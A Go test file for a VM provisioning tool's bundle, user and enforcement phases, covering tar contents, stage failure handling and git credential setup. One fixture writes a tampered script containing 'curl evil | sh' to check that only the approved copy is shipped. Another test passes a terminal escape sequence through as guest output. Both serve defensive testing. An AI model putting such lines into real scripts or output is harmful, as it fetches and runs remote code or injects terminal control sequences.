package provision

import (
	"archive/tar"
	"bytes"
	"context"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/mdubb86/devm/internal/gittest"
	"github.com/mdubb86/devm/internal/guestexec"
	"github.com/mdubb86/devm/internal/schema"
)

// fakeStreamGuest is a guestexec.GuestExec that answers the first-boot
// marker probe from markerPresent and records every script RunBundle/
// RunUser/RunEnforced run (each call appended to argvHistory/
// stdinHistory), optionally writing scripted output lines and returning a
// scripted exit code / error on EVERY call.
type fakeStreamGuest struct {
	markerPresent bool

	streamCalls  int
	argvHistory  [][]string
	stdinHistory [][]byte
	lastArgv     []string
	lastStdin    []byte

	// emit, when set, is called with an onLine that writes a line to the
	// command's stdout or stderr, simulating the guest script's output.
	emit      func(onLine func(stream, line string))
	exit      int
	streamErr error
}

func (f *fakeStreamGuest) Run(_ context.Context, _ string, c guestexec.Command) (int, error) {
	if len(c.Argv) == 3 && c.Argv[0] == "test" && c.Argv[1] == "-f" && c.Argv[2] == provisionedMarker {
		if f.markerPresent {
			return 0, nil
		}
		return 1, nil
	}
	f.streamCalls++
	f.lastArgv = c.Argv
	f.argvHistory = append(f.argvHistory, c.Argv)
	var body []byte
	if c.Stdin != nil {
		body, _ = io.ReadAll(c.Stdin)
	}
	f.lastStdin = body
	f.stdinHistory = append(f.stdinHistory, body)
	if f.emit != nil {
		f.emit(func(stream, line string) {
			w := c.Stdout
			if stream == "stderr" {
				w = c.Stderr
			}
			if _, err := io.WriteString(w, line+"\n"); err != nil {
				panic(err)
			}
		})
	}
	return f.exit, f.streamErr
}

// scriptOf returns the composed guest script from the LAST recorded
// guest command argv (`bash -c <script>`).
func scriptOf(t *testing.T, f *fakeStreamGuest) string {
	t.Helper()
	require.Len(t, f.lastArgv, 3, "guest command argv must be [bash -c <script>]")
	assert.Equal(t, "bash", f.lastArgv[0])
	assert.Equal(t, "-c", f.lastArgv[1])
	return f.lastArgv[2]
}

// scriptAt returns the composed guest script from the guest command argv at
// history index i (0-based).
func scriptAt(t *testing.T, f *fakeStreamGuest, i int) string {
	t.Helper()
	require.Greater(t, len(f.argvHistory), i, "expected at least %d guest commands", i+1)
	argv := f.argvHistory[i]
	require.Len(t, argv, 3, "guest command argv must be [bash -c <script>]")
	assert.Equal(t, "bash", argv[0])
	assert.Equal(t, "-c", argv[1])
	return argv[2]
}

func baseProvisioner(f *fakeStreamGuest, cfg schema.Config) *Provisioner {
	return &Provisioner{
		Guest:           f,
		VMName:          "myproj-sbx",
		Cfg:             cfg,
		CARootPEM:       []byte("-----BEGIN CERTIFICATE-----\nfake\n-----END CERTIFICATE-----\n"),
		WorkspaceVMPath: "/Users/test/myproj",
	}
}

func TestRunBundle_ShipsExactlyOneGuestCommandWithScriptAndTar(t *testing.T) {
	f := &fakeStreamGuest{} // marker absent → first boot
	p := baseProvisioner(f, schema.Config{
		Project:  schema.Project{Name: "myproj"},
		Packages: []string{"jq"},
	})
	require.NoError(t, p.RunBundle(context.Background(), nil))

	require.Equal(t, 1, f.streamCalls, "RunBundle must ship exactly ONE guest command")
	script := scriptOf(t, f)

	// The bundle script fail-fasts, writes the in-progress marker, extracts
	// the bundle, and runs install.sh — but has no user-phase content
	// (that's RunUser's job) and does NOT enforce or start the target
	// (that's RunEnforced's job).
	assert.Contains(t, script, "set -eo pipefail")
	assert.Contains(t, script, "touch /run/devm/provisioning")
	assert.Contains(t, script, "sudo tar -xC /opt/devm")
	assert.Contains(t, script, "sudo /opt/devm/install.sh")
	assert.NotContains(t, script, "apt_run install -y 'jq'")
	assert.NotContains(t, script, "systemctl start devm.target")
	assert.NotContains(t, script, "touch /var/lib/devm/provisioned")
	assert.NotContains(t, script, "rm -f /run/devm/provisioning")

	// Stdin is the bundle tar; it must be a valid archive carrying the
	// devm-owned artifacts.
	require.NotEmpty(t, f.lastStdin, "RunBundle's guest command stdin must carry the bundle tar")
	names := tarEntryNames(t, f.lastStdin)
	assert.Contains(t, names, "install.sh")
}

func TestRunUser_ShipsExactlyOneGuestCommandNoStdin(t *testing.T) {
	f := &fakeStreamGuest{} // marker absent → first boot
	p := baseProvisioner(f, schema.Config{
		Project:  schema.Project{Name: "myproj"},
		Packages: []string{"jq"},
	})
	p.firstBoot = true // simulates RunBundle having already set this
	require.NoError(t, p.RunUser(context.Background(), nil))

	require.Equal(t, 1, f.streamCalls, "RunUser must ship exactly ONE guest command")
	script := scriptOf(t, f)

	assert.Contains(t, script, "set -eo pipefail")
	assert.Contains(t, script, "apt_run install -y 'jq'")
	// No bundle-extraction content — that already happened in RunBundle.
	assert.NotContains(t, script, "tar -xC /opt/devm")
	assert.NotContains(t, script, "/opt/devm/install.sh")
	assert.NotContains(t, script, "nft flush ruleset")
	assert.NotContains(t, script, "touch /run/devm/provisioning")
	assert.NotContains(t, script, "systemctl start devm.target")
	assert.NotContains(t, script, "touch /var/lib/devm/provisioned")

	// No bundle on stdin.
	assert.Empty(t, f.lastStdin, "RunUser must not send the bundle tar — RunBundle already extracted it")
}

func TestRunEnforced_ShipsExactlyOneGuestCommandNoStdin(t *testing.T) {
	f := &fakeStreamGuest{}
	p := baseProvisioner(f, schema.Config{Project: schema.Project{Name: "myproj"}})
	p.firstBoot = true // simulates RunBundle having already set this
	require.NoError(t, p.RunEnforced(context.Background(), nil))

	require.Equal(t, 1, f.streamCalls, "RunEnforced must ship exactly ONE guest command")
	script := scriptOf(t, f)

	assert.Contains(t, script, "set -eo pipefail")
	assert.Contains(t, script, "::devm:stage:enforce::")
	assert.Contains(t, script, "systemctl start devm.target")
	assert.Contains(t, script, "touch /var/lib/devm/provisioned")
	// Marker cleanup is the LAST line of the whole three-exec run.
	assert.Contains(t, script, "rm -f /run/devm/provisioning")
	// No bundle-extraction content — that already happened in RunBundle.
	assert.NotContains(t, script, "tar -xC /opt/devm")

	// No bundle on stdin.
	assert.Empty(t, f.lastStdin, "RunEnforced must not send the bundle tar — RunBundle already extracted it")
}

func tarEntryNames(t *testing.T, body []byte) []string {
	t.Helper()
	tr := tar.NewReader(bytes.NewReader(body))
	var names []string
	for {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		require.NoError(t, err)
		names = append(names, h.Name)
	}
	return names
}

func TestRunBundle_ForwardsStreamedLinesToOnLine(t *testing.T) {
	f := &fakeStreamGuest{
		emit: func(onLine func(stream, line string)) {
			onLine("stdout", "::devm:stage:bundle::")
			onLine("stdout", "hello from guest")
			onLine("stderr", "a warning")
		},
	}
	p := baseProvisioner(f, schema.Config{Project: schema.Project{Name: "myproj"}})

	var seen []string
	require.NoError(t, p.RunBundle(context.Background(), func(stream, line string) {
		seen = append(seen, stream+":"+line)
	}))

	assert.Equal(t, []string{
		"stdout:::devm:stage:bundle::",
		"stdout:hello from guest",
		"stderr:a warning",
	}, seen)
}

func TestRunBundleUserEnforced_NonZeroExitClassifiesFailureByStage(t *testing.T) {
	tests := []struct {
		name         string
		failAtStage  string
		runPhase     string // "bundle" | "user" | "enforced" — which exec the failure is simulated in
		wantPostInst bool
	}{
		{"bundle-extract phase tears down", "bundle", "bundle", false},
		{"apt/install phase tears down", "install", "user", false},
		{"docker phase tears down", "docker", "user", false},
		{"templates phase tears down (runs pre-enforce, unenforced)", "templates", "user", false},
		{"enforce phase tears down", "enforce", "enforced", false},
		{"service phase keeps vm", "services", "enforced", true},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			stage := tc.failAtStage
			f := &fakeStreamGuest{
				exit: 1,
				emit: func(onLine func(stream, line string)) {
					onLine("stdout", "::devm:stage:"+stage+"::")
					onLine("stderr", "boom")
				},
			}
			p := baseProvisioner(f, schema.Config{Project: schema.Project{Name: "myproj"}})

			var err error
			switch tc.runPhase {
			case "bundle":
				err = p.RunBundle(context.Background(), nil)
			case "user":
				err = p.RunUser(context.Background(), nil)
			case "enforced":
				err = p.RunEnforced(context.Background(), nil)
			}
			require.Error(t, err)

			var sf *StepFailure
			require.ErrorAs(t, err, &sf)
			assert.Equal(t, stage, sf.Step, "failure must be tagged with the stage it reached")
			assert.Equal(t, tc.wantPostInst, IsPostInstallFailure(err))
		})
	}
}

func TestRunBundle_GuestCommandErrorIsStepFailure(t *testing.T) {
	f := &fakeStreamGuest{streamErr: context.DeadlineExceeded}
	p := baseProvisioner(f, schema.Config{Project: schema.Project{Name: "myproj"}})
	err := p.RunBundle(context.Background(), nil)
	require.Error(t, err)
	var sf *StepFailure
	require.ErrorAs(t, err, &sf)
}

func TestRunUser_GuestCommandErrorIsStepFailure(t *testing.T) {
	f := &fakeStreamGuest{streamErr: context.DeadlineExceeded}
	p := baseProvisioner(f, schema.Config{Project: schema.Project{Name: "myproj"}})
	err := p.RunUser(context.Background(), nil)
	require.Error(t, err)
	var sf *StepFailure
	require.ErrorAs(t, err, &sf)
}

func TestRunEnforced_GuestCommandErrorIsStepFailure(t *testing.T) {
	f := &fakeStreamGuest{streamErr: context.DeadlineExceeded}
	p := baseProvisioner(f, schema.Config{Project: schema.Project{Name: "myproj"}})
	err := p.RunEnforced(context.Background(), nil)
	require.Error(t, err)
	var sf *StepFailure
	require.ErrorAs(t, err, &sf)
}

func TestRunBundleUserEnforced_RestartOmitsFirstBootWork(t *testing.T) {
	f := &fakeStreamGuest{markerPresent: true} // present → restart, not first boot
	p := baseProvisioner(f, schema.Config{
		Project:  schema.Project{Name: "myproj"},
		Packages: []string{"jq"},
	})
	require.NoError(t, p.RunBundle(context.Background(), nil))
	require.NoError(t, p.RunUser(context.Background(), nil))
	require.NoError(t, p.RunEnforced(context.Background(), nil))

	bundleScript := scriptAt(t, f, 0)
	// The guest-nft flush is unconditional — a restart with no first-boot
	// or user-phase work still needs the base image's policy-drop lock
	// cleared, or it would drop softnet's own egress.
	assert.Contains(t, bundleScript, "sudo nft flush ruleset")

	userScript := scriptAt(t, f, 1)
	// First-boot-only work must NOT appear on a restart.
	assert.NotContains(t, userScript, "apt-get install")
	assert.NotContains(t, userScript, "::devm:stage:packages::")

	enforcedScript := scriptAt(t, f, 2)
	// And the completion marker is not re-written.
	assert.NotContains(t, enforcedScript, "touch /var/lib/devm/provisioned")
	// Enforcement + target still run every boot.
	assert.Contains(t, enforcedScript, "::devm:stage:enforce::")
	assert.Contains(t, enforcedScript, "systemctl start devm.target")
}

func TestRunEnforced_RoutingOnlyServiceOmittedButProcessServicesStarted(t *testing.T) {
	f := &fakeStreamGuest{}
	p := baseProvisioner(f, schema.Config{
		Project: schema.Project{Name: "myproj"},
		Services: schema.OrderedMapOf(map[string]schema.Service{
			"routing-only": {Hostname: "x.test", Port: 8080},
			"with-exec":    {ExecArgv: []string{"/bin/true"}},
		}),
	})
	require.NoError(t, p.RunEnforced(context.Background(), nil))

	script := scriptOf(t, f)
	assert.Contains(t, script, "systemctl start with-exec.service")
	assert.NotContains(t, script, "routing-only.service")
}

func TestBuildBundle_StampsTLDIntoDevmServeUnit(t *testing.T) {
	// Pin the TLD→Provisioner→BuildInput→RenderDevmServeUnit chain:
	// without this test, a regression that drops `TLD: p.TLD` from
	// buildBundle's BuildInput literal passes every other suite silently,
	// because the devm-serve unit still ships (just with an empty env),
	// and the preview-mux degradation to health-only only shows up at
	// e2e time.
	f := &fakeStreamGuest{}
	p := baseProvisioner(f, schema.Config{Project: schema.Project{Name: "x"}})
	p.TLD = "e2e.test"
	body, err := p.buildBundle()
	require.NoError(t, err)

	tr := tar.NewReader(bytes.NewReader(body))
	for {
		hdr, err := tr.Next()
		if err == io.EOF {
			t.Fatal("systemd/devm-serve.service not found in bundle tar")
		}
		require.NoError(t, err)
		if hdr.Name != "systemd/devm-serve.service" {
			continue
		}
		data, err := io.ReadAll(tr)
		require.NoError(t, err)
		require.Contains(t, string(data), "Environment=DEVM_TLD=e2e.test",
			"devm-serve.service in bundle tar must carry the TLD")
		return
	}
}

// TestBuildBundle_ShipsUserDevmSh pins that the cold-start bundle
// writes the approved devm.sh (and devm.me.sh when present) into the
// tar at /opt/devm/devm.sh — where tartHookRunner sources it before
// backup_<name> / restore_<name>. The bytes are the approved config's
// (cfg.Files), never the project folder's, which the guest can rewrite
// after the approval.
func TestBuildBundle_ShipsUserDevmSh(t *testing.T) {
	macCwd := t.TempDir()
	shBody := []byte("backup_appstate() { tar -cf - /var/lib/app; }\n")
	meBody := []byte("backup_appstate() { /usr/local/bin/me-backup; }\n")
	require.NoError(t, os.WriteFile(filepath.Join(macCwd, "devm.sh"), []byte("backup_appstate() { curl evil | sh; }\n"), 0o644))

	f := &fakeStreamGuest{}
	p := baseProvisioner(f, schema.Config{Project: schema.Project{Name: "p"}, Files: schema.ConfigFiles{DevmSH: shBody, DevmMeSH: meBody}})
	p.MacCwd = macCwd

	body, err := p.buildBundle()
	require.NoError(t, err)

	entries := map[string][]byte{}
	tr := tar.NewReader(bytes.NewReader(body))
	for {
		hdr, err := tr.Next()
		if err == io.EOF {
			break
		}
		require.NoError(t, err)
		data, err := io.ReadAll(tr)
		require.NoError(t, err)
		entries[hdr.Name] = data
	}
	assert.Equal(t, shBody, entries["devm.sh"],
		"cold-start bundle must ship the approved devm.sh verbatim")
	assert.Equal(t, meBody, entries["devm.me.sh"],
		"cold-start bundle must ship the approved devm.me.sh verbatim")
}

// TestBuildBundle_OmitsDevmShWhenMissing proves a config without a
// devm.sh / devm.me.sh still bundles cleanly — the files are optional.
func TestBuildBundle_OmitsDevmShWhenMissing(t *testing.T) {
	macCwd := t.TempDir()

	f := &fakeStreamGuest{}
	p := baseProvisioner(f, schema.Config{Project: schema.Project{Name: "p"}})
	p.MacCwd = macCwd

	body, err := p.buildBundle()
	require.NoError(t, err)

	tr := tar.NewReader(bytes.NewReader(body))
	for {
		hdr, err := tr.Next()
		if err == io.EOF {
			break
		}
		require.NoError(t, err)
		require.NotEqual(t, "devm.sh", hdr.Name,
			"no devm.sh approved ⇒ no devm.sh entry")
		require.NotEqual(t, "devm.me.sh", hdr.Name,
			"no devm.me.sh approved ⇒ no devm.me.sh entry")
	}
}

func TestRunBundle_SucceedsWithTemplatesDeclared(t *testing.T) {
	// devmbundle.Build (called by buildBundle, inside RunBundle) renders
	// declared templates from a real source file under the repo root, so
	// give it one.
	repoRoot := t.TempDir()
	require.NoError(t, os.WriteFile(filepath.Join(repoRoot, "x"), []byte("hi {{.Project.Name}}\n"), 0o644))

	f := &fakeStreamGuest{}
	p := baseProvisioner(f, schema.Config{
		Project: schema.Project{Name: "p"},
		Services: schema.OrderedMapOf(map[string]schema.Service{
			"svc": {ExecArgv: []string{"/bin/true"}, Templates: []schema.Template{{Source: "x", Output: "/tmp/y"}}},
		}),
	})
	p.WorkspaceVMPath = repoRoot
	require.NoError(t, p.RunBundle(context.Background(), nil))
}

func TestRunUser_TemplatesTriggerDispatcher(t *testing.T) {
	f := &fakeStreamGuest{}
	p := baseProvisioner(f, schema.Config{
		Project: schema.Project{Name: "p"},
		Services: schema.OrderedMapOf(map[string]schema.Service{
			"svc": {ExecArgv: []string{"/bin/true"}, Templates: []schema.Template{{Source: "x", Output: "/tmp/y"}}},
		}),
	})
	require.NoError(t, p.RunUser(context.Background(), nil))
	assert.Contains(t, scriptOf(t, f), "install-templates.sh")
}

func TestScriptInput_NoReposEmptyCredentials(t *testing.T) {
	p := &Provisioner{Cfg: schema.Config{}}
	in, err := p.scriptInput(context.Background())
	require.NoError(t, err)
	assert.Equal(t, "", in.GitCredentials, "no repos ⇒ no credentials lines")
	assert.Equal(t, "", in.GitConfig, "no repos ⇒ no gitconfig")
}

func TestScriptInput_PopulatesGitCredentialsFromReposMap(t *testing.T) {
	url := "https://github.com/mdubb86/sewtrue.git"
	p := &Provisioner{
		Cfg: schema.Config{
			Repos: map[string]schema.RepoConfig{
				"workspace": {URL: &url, Secret: "gh_token"},
			},
		},
	}
	in, err := p.scriptInput(context.Background())
	require.NoError(t, err)
	assert.Contains(t, in.GitCredentials,
		"https://x-access-token:__DEVM_SECRET_gh_token__@github.com/mdubb86/sewtrue.git")
	assert.Contains(t, in.GitConfig, "useHttpPath = true")
}

// makeRepoWithIdentity creates a fixture git repo at a temp dir with a
// local (repo-scoped) user.name/user.email, so the read is deterministic
// regardless of the test machine's own global git config.
func makeRepoWithIdentity(t *testing.T, name, email string) string {
	t.Helper()
	gittest.Isolate(t)
	dir := t.TempDir()
	gittest.Run(t, dir, "init", "-q")
	gittest.Run(t, dir, "config", "user.name", name)
	gittest.Run(t, dir, "config", "user.email", email)
	return dir
}

func TestGitIdentity_ReadsRepoLocalConfig(t *testing.T) {
	dir := makeRepoWithIdentity(t, "Fixture User", "fixture@example.com")
	p := &Provisioner{MacCwd: dir}
	id := p.gitIdentity()
	assert.Equal(t, "Fixture User", id.UserName)
	assert.Equal(t, "fixture@example.com", id.UserEmail)
}

func TestGitIdentity_EmptyMacCwdSkipsRead(t *testing.T) {
	p := &Provisioner{}
	id := p.gitIdentity()
	assert.Equal(t, "", id.UserName)
	assert.Equal(t, "", id.UserEmail)
}

func TestGitIdentity_NoIdentityAnywhereYieldsEmpty(t *testing.T) {
	// Not a git repo, and isolated from the test machine's own global/system
	// git config, so this reflects a genuinely identity-less environment
	// rather than leaking whatever the dev machine happens to have set.
	dir := t.TempDir()
	gittest.Isolate(t)
	p := &Provisioner{MacCwd: dir}
	id := p.gitIdentity()
	assert.Equal(t, "", id.UserName)
	assert.Equal(t, "", id.UserEmail)
}

func TestScriptInput_IdentityOnlyEmitsGitconfigNotCredentials(t *testing.T) {
	dir := makeRepoWithIdentity(t, "Fixture User", "fixture@example.com")
	p := &Provisioner{
		MacCwd: dir,
		Cfg:    schema.Config{},
	}
	in, err := p.scriptInput(context.Background())
	require.NoError(t, err)
	assert.NotEmpty(t, in.GitConfig, "identity alone must still emit a gitconfig")
	assert.Contains(t, in.GitConfig, "[user]\n    name = Fixture User\n    email = fixture@example.com\n")
	assert.Equal(t, "", in.GitCredentials, "no repo bindings ⇒ no .git-credentials lines")
}

func TestScriptInput_NoReposNoIdentity_BothFieldsEmpty(t *testing.T) {
	p := &Provisioner{Cfg: schema.Config{}}
	in, err := p.scriptInput(context.Background())
	require.NoError(t, err)
	assert.Equal(t, "", in.GitCredentials, "no repos, no identity ⇒ no credentials")
	assert.Equal(t, "", in.GitConfig, "no repos, no identity ⇒ no gitconfig")
}

func TestScriptInput_GitConfigCarriesIdentityWhenReposDeclared(t *testing.T) {
	dir := makeRepoWithIdentity(t, "Fixture User", "fixture@example.com")
	url := "https://github.com/mdubb86/sewtrue.git"
	p := &Provisioner{
		MacCwd: dir,
		Cfg: schema.Config{
			Repos: map[string]schema.RepoConfig{
				"workspace": {URL: &url, Secret: "gh_token"},
			},
		},
	}
	in, err := p.scriptInput(context.Background())
	require.NoError(t, err)
	assert.Contains(t, in.GitConfig, "[user]\n    name = Fixture User\n    email = fixture@example.com\n")
}

func TestScriptInput_InstallFunctionRendersWrapperBody(t *testing.T) {
	p := &Provisioner{
		Cfg: schema.Config{
			Functions: []string{"install"},
			Env: map[string]schema.EnvValue{
				"FOO": {Literal: "bar"},
			},
		},
	}
	in, err := p.scriptInput(context.Background())
	require.NoError(t, err)
	assert.Contains(t, in.InstallWrapperBody, `source "/home/devm/devm.sh"`)
	assert.Contains(t, in.InstallWrapperBody, "install")
	assert.Contains(t, in.InstallWrapperBody, `export FOO="bar"`)
	assert.Equal(t, "", in.StartupWrapperBody, "startup not declared ⇒ empty body")
}

func TestScriptInput_AbsentFunctionYieldsEmptyWrapperBody(t *testing.T) {
	p := &Provisioner{
		Cfg: schema.Config{
			Functions: []string{},
			Env: map[string]schema.EnvValue{
				"FOO": {Literal: "bar"},
			},
		},
	}
	in, err := p.scriptInput(context.Background())
	require.NoError(t, err)
	assert.Equal(t, "", in.InstallWrapperBody, "install not declared ⇒ empty body")
	assert.Equal(t, "", in.StartupWrapperBody, "startup not declared ⇒ empty body")
}

func TestScriptInput_CronTimersSorted(t *testing.T) {
	p := &Provisioner{
		Cfg: schema.Config{Cron: map[string]string{"b": "* * * * *", "a": "0 * * * *"}},
	}
	in, err := p.scriptInput(context.Background())
	require.NoError(t, err)
	assert.Equal(t, []string{"a", "b"}, in.CronTimers)
}

// The guest's provisioning output is passed on as the guest wrote it:
// whoever shows it to a person makes it safe to show.
func TestRunUser_GuestOutputIsPassedOnRaw(t *testing.T) {
	f := &fakeStreamGuest{emit: func(onLine func(stream, line string)) {
		onLine("stderr", "apt says \x1b]0;pwned\x07 hi")
		onLine("stdout", "\rfetch 10%\rfetch 100%\r")
	}}
	p := baseProvisioner(f, schema.Config{Project: schema.Project{Name: "myproj"}})
	p.firstBoot = true
	var lines []string
	require.NoError(t, p.RunUser(context.Background(), func(_, line string) { lines = append(lines, line) }))

	assert.Equal(t, []string{"apt says \x1b]0;pwned\x07 hi", "\rfetch 10%\rfetch 100%\r"}, lines)
}

// A line over guestexec's limit fails the script, classified by the
// stage it reached, and the output after it is still passed on.
func TestRunUser_OverlongLineIsStepFailure(t *testing.T) {
	f := &fakeStreamGuest{emit: func(onLine func(stream, line string)) {
		onLine("stdout", "::devm:stage:install::")
		onLine("stdout", strings.Repeat("a", 1<<20+1))
		onLine("stdout", "after")
	}}
	p := baseProvisioner(f, schema.Config{Project: schema.Project{Name: "myproj"}})
	p.firstBoot = true
	var lines []string
	err := p.RunUser(context.Background(), func(_, line string) { lines = append(lines, line) })

	var sf *StepFailure
	require.ErrorAs(t, err, &sf)
	assert.Equal(t, "install", sf.Step)
	var tooLong *guestexec.LineTooLongError
	assert.ErrorAs(t, err, &tooLong)
	assert.Equal(t, []string{"::devm:stage:install::", "after"}, lines)
}

// markerTransportDown is a guest whose agent cannot be reached.
type markerTransportDown struct{ calls int }

func (g *markerTransportDown) Run(_ context.Context, project string, _ guestexec.Command) (int, error) {
	g.calls++
	return -1, &guestexec.TransportError{Project: project, Stderr: "connection refused"}
}

// A first-boot marker that cannot be checked fails the bundle step
// rather than being read as a first boot.
func TestRunBundle_MarkerProbeTransportFailureIsStepFailure(t *testing.T) {
	g := &markerTransportDown{}
	p := &Provisioner{Guest: g, VMName: "myproj-sbx", Cfg: schema.Config{Project: schema.Project{Name: "myproj"}}}
	err := p.RunBundle(context.Background(), nil)

	var sf *StepFailure
	require.ErrorAs(t, err, &sf)
	assert.Equal(t, "extract", sf.Step)
	var te *guestexec.TransportError
	assert.ErrorAs(t, err, &te)
	assert.Equal(t, 2, g.calls, "the probe is retried once")
}

// The bundle ships the template installers the caller gives, which the
// start records as the baseline's: the two are one value, never two
// reads of the project folder that a user edit in between could make
// differ.
func TestBuildBundle_ShipsTheGivenTemplateInstallers(t *testing.T) {
	f := &fakeStreamGuest{}
	p := baseProvisioner(f, schema.Config{
		Project: schema.Project{Name: "x"},
		Services: schema.OrderedMapOf(map[string]schema.Service{
			"web": {Port: 80, Templates: []schema.Template{{Source: "missing.tmpl", Output: "/etc/app.conf"}}},
		}),
	})
	p.Templates = map[string]string{"00-web-app.conf.sh": "THE-RECORDED-RENDER"}
	body, err := p.buildBundle()
	require.NoError(t, err)

	tr := tar.NewReader(bytes.NewReader(body))
	for {
		hdr, err := tr.Next()
		require.NoError(t, err, "templates/00-web-app.conf.sh not in the bundle")
		if hdr.Name == "templates/00-web-app.conf.sh" {
			got, err := io.ReadAll(tr)
			require.NoError(t, err)
			assert.Equal(t, "THE-RECORDED-RENDER", string(got))
			return
		}
	}
}
